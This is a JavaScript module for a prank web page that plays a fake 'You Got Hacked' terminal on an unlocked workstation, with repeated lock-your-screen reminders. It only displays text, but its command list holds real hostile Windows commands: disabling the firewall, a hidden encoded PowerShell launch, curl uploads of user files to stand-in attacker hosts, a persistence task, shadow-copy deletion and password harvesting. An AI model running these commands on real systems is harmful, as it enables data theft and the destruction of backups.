import { escapeHtml, randomFrom, randomInt, pathSafe, formatBoss, firstName } from '../../assets/js/utils.js';

const FILES = [
  'Documents\\salary_negotiation_2026.docx',
  'Documents\\performance_review_FINAL.pdf',
  'Documents\\complaints_about_${BOSS}.txt',
  'Desktop\\definitely_not_resume.docx',
  'Pictures\\office_party_2024_compromising.jpg',
  'Pictures\\screenshots\\${BOSS}_meeting_notes.png',
  'Downloads\\interview_questions_competitor.pdf',
  'AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data',
  'AppData\\Roaming\\Microsoft\\Teams\\IndexedDB\\messages.log',
  'OneDrive\\Personal\\tax_return_2025.pdf',
  'OneDrive\\Personal\\bank_statements_2025.zip',
  'Documents\\side_project_business_plan.docx',
  'Videos\\webcam_recordings\\monday_morning.mp4',
];

const TARGETS = [
  'darkweb-market.onion',
  '203.0.113.${RND}',
  'exfil-${RND}.bot.cn',
  'pastebin.cx/raw/${RND}',
  '${BOSS_EMAIL}',
];

// Reminder lines — sprinkled in regularly so the prank reads as a screen-lock
// reminder on a second look, not a real breach. The whole point of the joke
// is "this could have been real, lock your screen next time".
const REMINDERS = [
  (n) => `[i] ROOT CAUSE: user "${n}" did not lock their screen`,
  (n) => `[!] this would not have happened if ${n} had pressed WIN+L`,
  (n) => `[i] friendly reminder from IT: WIN+L locks your computer`,
  (n) => `[i] this is what an unlocked screen costs you, ${n}`,
  (n) => `[!] policy violation: SCR-001 — screen left unattended and unlocked`,
  (n) => `[i] lesson of the day: lock your screen, ${n}. every time.`,
  (n) => `[*] ${n} has now been added to the "did not lock screen" leaderboard`,
  (n) => `[!] this terminal is brought to you by ${n}'s unlocked workstation`,
  (n) => `[i] security tip: press WIN+L every time you leave your desk`,
  (n) => `[!] do not panic — this is a screen-lock awareness exercise. (but the next one might not be.)`,
];

// Plausible-looking "attacker" commands that get typed out before the output dumps.
const COMMANDS = [
  (ctx) => `whoami /priv`,
  (ctx) => `net user ${ctx.safeName} /domain`,
  (ctx) => `reg query "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"`,
  (ctx) => `netsh advfirewall set allprofiles state off`,
  (ctx) => `powershell -nop -w hidden -enc ${randomBase(28)}`,
  (ctx) => `tasklist /svc | findstr Defender`,
  (ctx) => `dir "C:\\Users\\${ctx.safeName}\\Documents" /s /b | findstr /i "salary password .pst"`,
  (ctx) => `type "C:\\Users\\${ctx.safeName}\\AppData\\Roaming\\Microsoft\\Teams\\Cookies"`,
  (ctx) => `curl -X POST -F file=@C:\\Users\\${ctx.safeName}\\${randomFrom(FILES).replace(/\$\{BOSS\}/g, pathSafe(ctx.bossName))} https://${randomFrom(TARGETS).replace(/\$\{RND\}/g, randomInt(10, 250)).replace(/\$\{BOSS_EMAIL\}/g, ctx.bossEmail)}/upload`,
  (ctx) => `schtasks /create /tn "WindowsUpdateService" /tr "C:\\Users\\${ctx.safeName}\\AppData\\Roaming\\svchost32.exe" /sc onlogon /rl HIGHEST`,
  (ctx) => `wmic shadowcopy delete /nointeractive`,
  (ctx) => `rundll32.exe keymgr.dll,KRShowKeyMgr`,
  (ctx) => `findstr /si "password" *.txt *.xml *.ini > C:\\Users\\${ctx.safeName}\\AppData\\Local\\Temp\\loot.txt`,
];

function randomBase(n) {
  const chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';
  let s = '';
  for (let i = 0; i < n; i++) s += chars[Math.floor(Math.random() * chars.length)];
  return s;
}

function fmt(template, vars) {
  return template.replace(/\$\{(\w+)\}/g, (_, k) => vars[k] ?? '');
}

export default {
  id: 'hacked',
  name: 'You Got Hacked',
  description: 'Fake intrusion terminal exfiltrating their files.',
  supportsTone: false,

  render({ name, boss }, root) {
    const safeName = pathSafe(name);
    const bossName = formatBoss(boss);
    const bossEmail = `${firstName(bossName).toLowerCase() || 'manager'}@external-attacker.ru`;
    const ctx = { safeName, bossName, bossEmail };
    const stop = { cancelled: false };

    root.innerHTML = `
      <div class="hk-root">
        <div class="hk-statusbar">
          <span class="blink"></span>
          <span>⚠ INTRUSION IN PROGRESS — TARGET: ${escapeHtml(name.toUpperCase())}</span>
          <span class="spacer"></span>
          <span class="meta">SESSION <span id="hk-sess">00:00:14</span> · EXFIL <span id="hk-exfil">0.0</span> GB · LOCK YOUR SCREEN NEXT TIME</span>
        </div>
        <div class="hk-term" id="hk-term"></div>
      </div>
    `;

    const term = root.querySelector('#hk-term');
    const sessEl = root.querySelector('#hk-sess');
    const exfilEl = root.querySelector('#hk-exfil');

    const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
    const startedAt = Date.now() - 14 * 1000;
    let exfilGb = 0;

    const trim = () => {
      while (term.childElementCount > 60) term.removeChild(term.firstChild);
    };

    const appendLine = (html, cls = '') => {
      const div = document.createElement('span');
      div.className = `hk-line ${cls}`;
      div.innerHTML = html;
      term.appendChild(div);
      trim();
      return div;
    };

    // Type a "$ command" line one character at a time, then return it.
    const typeCommand = async (text) => {
      const line = document.createElement('span');
      line.className = 'hk-line cmd';
      line.innerHTML = `<span class="prompt">root@shadow-net:~#</span> <span class="typed"></span><span class="cursor"></span>`;
      term.appendChild(line);
      trim();
      const typedEl = line.querySelector('.typed');
      for (let i = 0; i < text.length; i++) {
        if (stop.cancelled) return;
        typedEl.appendChild(document.createTextNode(text[i]));
        // Vary speed: faster on long commands, occasional pauses on punctuation.
        const ch = text[i];
        await sleep(ch === ' ' ? randomInt(8, 28) : randomInt(6, 22));
      }
      // Remove cursor after command is typed.
      line.querySelector('.cursor')?.remove();
    };

    const tick = () => {
      if (stop.cancelled) return;
      const elapsed = Math.floor((Date.now() - startedAt) / 1000);
      const m = String(Math.floor(elapsed / 60)).padStart(2, '0');
      const s = String(elapsed % 60).padStart(2, '0');
      sessEl.textContent = `00:${m}:${s}`;
      exfilEl.textContent = exfilGb.toFixed(1);
    };
    const tickIv = setInterval(tick, 250);

    const appendReminder = () => {
      const line = randomFrom(REMINDERS)(name);
      appendLine(escapeHtml(line), 'warn');
    };

    (async () => {
      // Quick intro: a couple of recon commands and warnings.
      const intro = [
        ['warn', `[!] Session hijacked. ${name} did not lock their screen.`],
        ['ok',   '[+] Reverse shell established on TCP 4444'],
        ['',     `[*] Target user: ${name}   host: WIN-${safeName.toUpperCase().slice(0,6)}-PC`],
        ['ok',   '[+] Privileges escalated → NT AUTHORITY\\SYSTEM'],
        ['warn', `[i] root cause analysis: subject did not press WIN+L`],
      ];
      for (const [cls, body] of intro) {
        if (stop.cancelled) return;
        appendLine(escapeHtml(body), cls);
        await sleep(randomInt(60, 150));
      }

      // Main loop: type a command, dump output, exfil a file, repeat.
      while (!stop.cancelled) {
        // Drop a screen-lock reminder ~30% of iterations so the joke is
        // recognizable on second glance.
        if (Math.random() < 0.3) {
          appendReminder();
          await sleep(randomInt(80, 180));
          if (stop.cancelled) return;
        }

        const cmd = randomFrom(COMMANDS)(ctx);
        await typeCommand(cmd);
        if (stop.cancelled) return;
        await sleep(randomInt(80, 180));

        // Random short output block.
        const outputs = randomInt(1, 4);
        for (let i = 0; i < outputs; i++) {
          if (stop.cancelled) return;
          const file = fmt(randomFrom(FILES), { BOSS: pathSafe(bossName) });
          const target = fmt(randomFrom(TARGETS), {
            RND: randomInt(10, 250),
            BOSS_EMAIL: bossEmail,
          });
          const path = `C:\\Users\\${safeName}\\${file}`;
          const size = +(Math.random() * 18 + 0.2).toFixed(1);
          exfilGb += size / 1000;

          appendLine(`[>] uploading ${escapeHtml(path)} (${size} MB) → ${escapeHtml(target)}`, '');
          await sleep(randomInt(40, 120));
          if (stop.cancelled) return;
          const pct = randomInt(70, 100);
          appendLine(`    ${'█'.repeat(Math.floor(pct/5))}${'░'.repeat(20 - Math.floor(pct/5))}  ${pct}%`, pct === 100 ? 'ok' : '');
          await sleep(randomInt(40, 120));

          if (Math.random() < 0.18) {
            appendLine(escapeHtml(`[!] forwarding copy to ${bossEmail}`), 'warn');
            await sleep(60);
          }
          if (Math.random() < 0.10) {
            appendLine(`[!] webcam frame captured → public mirror`, 'warn');
            await sleep(60);
          }
        }
        await sleep(randomInt(120, 280));
      }
    })();

    return () => {
      stop.cancelled = true;
      clearInterval(tickIv);
    };
  },
};
